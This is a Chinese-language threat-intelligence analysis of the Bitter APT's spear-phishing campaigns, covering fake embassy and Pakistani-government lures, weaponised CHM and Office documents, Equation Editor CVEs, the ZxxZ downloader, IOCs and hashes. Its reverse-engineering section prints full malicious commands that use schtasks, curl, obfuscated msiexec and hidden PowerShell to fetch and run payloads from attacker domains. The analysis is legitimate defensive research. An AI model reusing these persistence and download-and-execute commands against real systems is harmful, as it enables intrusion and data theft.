# [APT] Bitter（T-APT-17）假驻华使馆邀请RAR内嵌CHM与Excel漏洞诱饵

* **攻击类型**：国家级 APT 定向鱼叉钓鱼与低交互容器/Office 公式漏洞投毒（冒充驻华外交使馆/巴方军警公文诱骗 + `.rar` 内嵌 `.chm` 帮助文件与公式编辑器漏洞 `.rtf`/`.xlsx` + `schtasks` 计划任务与 `ZxxZ` 间谍下载器）
* **活跃时间与地区**：Bitter（又名 T-APT-17 / 蔓灵花）自 2013 年起长期活跃；孟加拉国高官定向行动始于 2021 年 8 月（Cisco Talos 2022 年 5 月 11 日披露）；中国核能与学术界专项钓鱼行动延续 2021–2023 年态势（Intezer 2023 年 3 月 24 日披露）；2025 年 11 月在野持续捕获武器化 `.chm` 与 Word 模板实样 · 主要波及中国（核能行业与高校涉核研究机构）、孟加拉国（警察快速行动营 RAB 高级军官）、巴基斯坦与沙特阿拉伯 · 定量指标：Intezer 专项披露捕获 7 封高可信冒充吉尔吉斯斯坦驻华大使馆的完整钓鱼邮件样本、3 个 RAR 归档、1 个 XLS 与 2 个 CHM 载荷；Cisco Talos 披露 6 个关联 RTF/XLS 诱饵文档、4 个 `ZxxZ` 载荷样本及 7 个仿冒巴方政务/gmail 发件身份（未披露具体中招主机总数）
* **涉事软件与样本**：
  * **仿冒身份与邮箱**：冒充吉尔吉斯斯坦驻华大使馆（Embassy in Beijing）及真实外交武官（attaché）使用免费邮箱发信；另在孟加拉国行动中利用 Zimbra Webmail（`8.8.15_GA_4101`）+ JavaMail 伪造巴基斯坦政务域名及伪装账号发信：`arc@desto[.]gov[.]pk`、`so.dc@pc[.]gov[.]pk`、`mem_psd@pc[.]gov[.]pk`、`chief_pia@pc[.]gov[.]pk`、`ddscm2@pof[.]gov[.]pk`、`cdrrab13bd@gmail[.]com`、`rab3tikatuly@gmail[.]com`
  * **武器化诱饵文档与文件名**：`Passport Fee Dues.xlsx`、`List of Numbers to be verified.xlsx`、`ASP AVIJIT DAS.doc`、`Addl SP Hafizur Rahman.doc`、`Addl SP Hafizur Rahman.xlsx`、`Registered Cases List.xlsx`；Intezer 披露诱饵 SHA-256：`b2566755235c1df3371a7650d94339e839efaa85279656aa9ab4dc4f2d94bbfa`（RAR）、`07504fcef717e6b74ed381e94eab5a9140171572b5572cda87b275e3873c8a88`（XLS）、`06b4c1f46845cee123b2200324a3ebb7fdbea8e2c6ef4135e3f943bd546a2431`（CHM）、`ded0635c5ef9c3d63543abc36a69b1176875dba84ca005999986bd655da3a446`（CHM）
  * **恶意家族与落地载荷**：`ZxxZ`（32 位 Visual C++ 下载器木马，伪装为 Windows 安全更新服务，落地文件名 `Update.exe`、`ntfsc.exe`、`nx`、`RdxFactory.exe`、`dwmcor.exe`，Talos 披露载荷 SHA-256：`fa0ed2faa3da831976fee90860ac39d50484b20bee692ce7f0ec35a15670fa92` 等 4 枚）；关联 Bitter 武器库还包含 `Bitter RAT`、`Artra downloader`、`SlideRAT`、`AndroRAT`
  * **本地归档实样**：
    * `212th_Confirm_Minutes.chm`（`412,628` 字节 ITSF/LZX 编译帮助文件，2025-11-13 捕获，SHA-256：`dd057578e314f94674eeb319b2b16cfab56ab6103b1332dc5459694d74226045`）
    * `Normal.dotm` 关联 OOXML 文档实样（`.doc` 命名之 PK/OOXML 容器，`20,403` 字节，含 15 个 ZIP 条目，2025-11-07 捕获，SHA-256：`a39a26838e6bc26502ff0b562a3a098d55c5ad5b6daf4405469ce5e11f2192a4`）
  * **C2 与托管域名**：`qwavemediaservice[.]net`、`mirzadihatti[.]com`、`coauthcn[.]com`、`olmajhnservice[.]com`、`levarisnetqlsvc[.]net`、`urocakpmpanel[.]com`、`tomcruefrshsvc[.]com`、`autodefragapp[.]com`、`helpdesk[.]autodefragapp[.]com`（解析至 AWS Global Accelerator 静态 IP `99[.]83[.]154[.]118`，同 IP 亦关联 `mswsceventlog[.]net`）
  * **利用漏洞与系统原语**：Microsoft Office 公式编辑器漏洞 `CVE-2017-11882`、`CVE-2018-0798`、`CVE-2018-0802`（历史上亦曾利用 `CVE-2021-28310`）；Windows 离地工具 `hh.exe`（CHM 帮助查看器）、`schtasks.exe`、`msiexec.exe`、`curl.exe`、`powershell.exe`

---

### 攻击链路完整还原（按阶段融合：行为序列 × 真实诱骗原话 × 对应实景截图）

#### 阶段 1：高仿真外交/军警身份冒充与定向鱼叉投递

* **行为序列与强迫交互**：
  1. **案例一（中国核能与涉核高校，2021–2023 年）**：Bitter 发出至少 7 封高度定制的鱼叉钓鱼邮件，发件人显示名刻意拼装为 `"Embassy in Beijing"`，使用免费邮箱发信规避域名信誉拦截，并在邮件落款中完整盗用**吉尔吉斯斯坦驻华大使馆某真实在职武官（attaché）**的姓名与职务详情——收件人若通过搜索引擎、LinkedIn 或吉尔吉斯斯坦外交部官网核验，均可查到该外交官的真实履历，以此大幅降低警戒心。
  2. 邮件正文中熟练引用国际原子能机构（IAEA）、中国国际问题研究院（CIIS）、战略联盟（strategic alliances）与核学说（nuclear doctrines）等专业议题，邀请目标参加相关会议，并引导下载打开随附的 `.rar` 压缩包（利用 RAR 绕过不解压直接扫描附件的静态网关检测）。
  3. **案例二（孟加拉国警察快速行动营 RAB 高官，2021 年 8 月起）**：攻击者利用存在配置缺陷或被控的巴基斯坦境内 Zimbra 邮件服务器（`8.8.15_GA_4101`）与 JavaMail 伪造不存在的巴基斯坦政府机构邮箱（如 `arc@desto[.]gov[.]pk`、`so.dc@pc[.]gov[.]pk`）发送业务公文邮件，要求目标核对或审阅附件中的通话详单（CDR）、待核查号码清单、已登记案件清单或护照费用欠款表。
* **真实诱骗原话 / 界面文案**：

> **【冒充驻华使馆发件显示名与核心诱饵术语（Intezer 报告）】**
> * 发件显示身份：`"Embassy in Beijing"`（北京大使馆）并附真实吉尔吉斯斯坦驻华使馆武官姓名与职务落款
> * 诱饵主题关键词：`"International Atomic Energy Agency (IAEA)"`、`"China Institute of International Studies (CIIS)"`、`"strategic alliances"`、`"nuclear doctrines"`
>
> **【孟加拉国军警目标钓鱼邮件主题与附件文件名（Cisco Talos 报告）】**
> * 邮件主题：`"CDR"`、`"Application for CDR"`、`"List of Numbers to be verified"`、`"List of registered cases"`
> * 附件诱饵名：`"Passport Fee Dues.xlsx"`、`"List of Numbers to be verified.xlsx"`、`"ASP AVIJIT DAS.doc"`、`"Addl SP Hafizur Rahman.doc"`、`"Addl SP Hafizur Rahman.xlsx"`、`"Registered Cases List.xlsx"`
> * **【原文转述话术】**：发件人要求目标审阅或核实随附的恶意文档，声称其中包含通话详单（CDR）、待核查电话号码清单或已登记案件列表。

#### 阶段 2：诱导解压运行低交互 CHM 帮助文件或含漏洞 Office 文档

* **行为序列与强迫交互**：
  1. 目标解压 `.rar` 后双击内嵌的 `.chm` 编译 HTML 帮助文件（如 2025 年 11 月实样 `212th_Confirm_Minutes.chm` 冒充委员会第 212 次会议确认纪要）或 `.rtf`/`.xlsx` 文档。
  2. **CHM 路线优势**：`.chm` 直接调用 Windows 原生可信程序 `hh.exe` 解析运行，无需依赖带漏洞的旧版 Office 且不受 Office 宏默认禁用限制；部分新版本 CHM 打开后还会在前台弹出一张疑似涉及中共中央统战部（UFWD）内容的中文图片作为阅读掩护，让受害者误以为确实打开了会议背景资料。
  3. **Office 漏洞路线**：打开 `.rtf`（无掩护正文）或 `.xlsx` 后无需点击“启用宏”，Microsoft Word/Excel 自动唤起内嵌 `Equation 3.0` 对象（Microsoft Equation Editor），静默触发 `CVE-2017-11882` 栈溢出（RTF）或 `CVE-2018-0798` / `CVE-2018-0802` 内存破坏漏洞（Excel）执行 ROP 与加密 Shellcode。
* **真实诱骗原话 / 界面文案**：

> **【2025-11 本地实样诱饵文件名】**
> * `"212th_Confirm_Minutes.chm"`（第 212 次会议确认纪要）
> * **【原文转述话术（Intezer 报告 CHM V3 掩护图）】**：最新版本 CHM 在打开时向受害者展示一张看似引用中共中央统战部（United Front Work Department）内容的中文图文页面作为视觉掩护。

#### 阶段 3：计划任务持久化、`curl`/`msiexec` 离地拉取与目标筛查

* **行为序列与强迫交互**：
  1. **CHM V1 路线**：利用 `cmd /c` 字符插字符号 `^` 混淆命令，创建伪装名为 `AdobeUpdater` 的计划任务（每 15 分钟执行一次），通过 `msiexec /i` 携带 `%computername%*%username%` 远端请求 `mirzadihatti[.]com/css/try.php`。
  2. **CHM V2 路线**：解码执行隐藏窗口的 PowerShell，创建伪装名为 `WinSecurity` 的计划任务（每 15 分钟执行一次），调用 Windows 10+ 内置 `curl` 从 `coauthcn[.]com/hbz.php?id=%computername%` 下载伪装为图片的脚本 `%LOCALAPPDATA%\pic.jpg`，暂停 9 秒后通过 `more | powershell` 管道无文件执行并删去 `pic.jpg`。
  3. **Excel / RTF 漏洞路线**：Excel 漏洞直接创建两项计划任务，分别如 `WindowsDWMDWMCORE`（每 15 分钟 `curl` 下载 `dwmcor.exe`）与 `WindowsDWMDWMCORELIB`（每 20 分钟启动），或在孟加拉国行动中于 Tasks 下建 `RdxFact` 文件夹创建 `Rdx`（每 5 分钟通过 `curl` 下载 `RdxFactory.exe` 至公共用户音乐目录）与 `RdxFac`（5 分钟后运行）；RTF 漏洞则直接创建 `C:\$Utf` 目录并从 `olmajhnservice[.]com/nxl/nx` 拉取载荷。
  4. **服务器侧静默筛选**：Intezer 测试发现多个活跃 C2 面对初次心跳请求会先返回**空 MSI 文件**，由操作员审阅后台回传的计算机名与用户名日志，确认属于高价值目标后才手动替换为真实远控载荷，降低暴露风险。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段面向用户的新增欺骗性 UI 文案（所有任务名均伪装为 `AdobeUpdater`、`WinSecurity`、`WindowsDWMDWMCORE` 等系统或常见软件服务名称）。

#### 阶段 4：伪装 Windows 安全更新服务驻留与 `ZxxZ` 远控窃密

* **行为序列与强迫交互**：
  1. 孟加拉国行动中拉取的二阶段 `ZxxZ`（文件名伪装为 `Update.exe`、`ntfsc.exe` 或 `nx`）落盘至 `%LOCALAPPDATA%` 目录，以中等完整性权限冒充 Windows 安全更新服务运行（Bitter 在其他行动中亦会使用写入 `%APPDATA%\Microsoft\Templates\Normal.dotm` 等模板持久化或投放 `Bitter RAT` / `SlideRAT`）。
  2. `ZxxZ` 启动后在内存中 XOR 解密隐藏字符串，调用 `CreateToolhelp32Snapshot`、`Process32First`、`Process32Next` 枚举正在运行的 Windows Defender 与 Kaspersky 杀毒进程，同时采集计算机名、用户名及注册表中的 Windows 操作系统版本。
  3. 载荷向躲在 AWS Global Accelerator IP（`99[.]83[.]154[.]118`）背后的 C2 `helpdesk[.]autodefragapp[.]com`（请求路径 `xnb/dxagt5avbb2.php?txt=` 与 `data1.php?id=`）发送以 `"ZxxZ"` 分隔的设备指纹，接收缺失 `MZ` 头的 PE 载荷字节流后补全并写入 `%LOCALAPPDATA%\Debug\<program name>.exe`，通过 `ShellExecuteA` 启动执行键盘记录、文件窃取或浏览器凭据盗取组件；若下载失败，将自动重试最多 225 次后拉起自身并退出。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段界面弹窗文案（以“Windows Security update”等后台进程伪装与隐蔽执行为主）。

---

### 真实样本静态逆向与代码对抗特征

* **Excel 公式编辑器漏洞创建的计划任务命令（Intezer 披露）**：
  ```bat
  "C:\Windows\System32\schtasks.exe" /create /sc MINUTE /mo 15 /TN WindowsDWMDWMCORE /TR "cmd /c start /min curl --output %AppData%\dwmcor.exe -O ""https://qwavemediaservice[.]net/hkcu/qt.php/?dt=%computername%-QT-2&ct=QT""" /f
  "C:\Windows\System32\schtasks.exe" /create /sc MINUTE /mo 20 /TN WindowsDWMDWMCORELIB /TR "%AppData%\dwmcor.exe" /f
  ```
* **CHM V1 与 V2 混淆执行命令（Intezer 逆向）**：
  * V1 字符脱字号（`^`）混淆 `msiexec` 远程安装：
    ```bat
    "C:\Windows\System32\schtasks.exe" /create /sc minute /mo 15 /tn AdobeUpdater /tr "%coMSPec% /c s^t^a^rt /^m^i^n m^s^i^e^xe^c ^/^i htt^p:/^/mirz^adih^atti^[.]com^/cs^s/t^ry.php?h=%computername%*%username% /^q^n ^/^norestart" /ft
    ```
  * V2 解码后 PowerShell 伪装图片脚本管道执行与自删除：
    ```bat
    schtasks /create /tn WinSecurity /sc minute /mo 15 /tr "powershell.exe -WindowStyle Hidden -command curl -o %LOCALAPPDATA%\pic.jpg https://coauthcn[.]com/hbz.php?id=%computername%;timeout 9;more %LOCALAPPDATA%\pic.jpg|powershell;timeout 9;del %LOCALAPPDATA%\pic.jpg" /f
    ```
* **`ZxxZ` 下载器通信协议与反分析特征（Cisco Talos 逆向）**：
  * **字符串加密与安全软件探测**：`WinMain` 内关键路径与 URL 经逐字节 XOR 解密存入数组；调用 `CreateToolhelp32Snapshot` 遍历进程列表排查 Windows Defender 与 Kaspersky。
  * **自定义 `ZxxZ` 协议格式**：
    * 上行指纹：`<计算机名>ZxxZ<用户名>ZxxZ<Windows注册表版本>`
    * 下行指令格式：`<id><user>:"<Program name">`
    * 下行可执行载荷包模式：`<0或多个字节>ZxxZ<去除MZ头的PE数据>`（保存至 `%LOCALAPPDATA%\Debug\<program name>.exe` 后调用 `ShellExecuteA`）
    * 状态操作码：`DN-S`（下载成功）、`RN_E`（运行错误），失败重试上限 `225` 次。
* **本地归档实样静态校验锚点**：
  * `212th_Confirm_Minutes.chm`（`dd057578e314...`，`412,628` 字节）：文件头魔数 `49545346`（ITSF/CHM 容器），内含 LZX 压缩流（`printable_ratio=0.155`），通过系统 `hh.exe` 承载执行。
  * `Normal.dotm` 关联 OOXML 实样（`a39a26838e6b...`，`20,403` 字节）：虽以 `.doc` 扩展名落盘，但实测文件头魔数为 `50 4b 03 04`（PK/OOXML ZIP 容器，内含 15 个条目），体现其模板/文档容器伪装与扩展名混淆手法。

---

### 来源清单（权威网页 + 真实样本归档）

* **权威网页报告**：
  * [Phishing Campaign Targets Chinese Nuclear Energy Industry - Intezer](https://intezer.com/blog/phishing-campaign-targets-nuclear-energy-industry)
  * [Bitter APT adds Bangladesh to their targets - Cisco Talos](https://blog.talosintelligence.com/bitter-apt-adds-bangladesh-to-their)
* **真实下载样本**：
  * **Bitter 武器化会议纪要 `212th_Confirm_Minutes.chm`**：SHA-256：`dd057578e314f94674eeb319b2b16cfab56ab6103b1332dc5459694d74226045`（MalwareBazaar 来源池标签：`apt, Bitter, chm`） | 本地归档路径：`样本总库_All_Samples/05_APT与其他_APT_and_Other/Windows/malicious_samples/raw_archives/Bitter-CHM-Spearphish_dd057578e314_dd057578e314f94674eeb319b2b16cfab56ab6103b1332dc5459694d74226045.zip`、`样本总库_All_Samples/05_APT与其他_APT_and_Other/Windows/malicious_samples/payloads/Bitter-CHM-Spearphish_dd057578e314f946.chm`
  * **Bitter 关联 OOXML 模板文档实样**：SHA-256：`a39a26838e6bc26502ff0b562a3a098d55c5ad5b6daf4405469ce5e11f2192a4`（MalwareBazaar 来源池） | 本地归档路径：`样本总库_All_Samples/05_APT与其他_APT_and_Other/Windows/malicious_samples/raw_archives/Bitter-NormalDotm-Persistence_a39a26838e6b_a39a26838e6bc26502ff0b562a3a098d55c5ad5b6daf4405469ce5e11f2192a4.zip`、`样本总库_All_Samples/05_APT与其他_APT_and_Other/Windows/malicious_samples/payloads/Bitter-NormalDotm-Persistence_a39a26838e6bc265.doc`
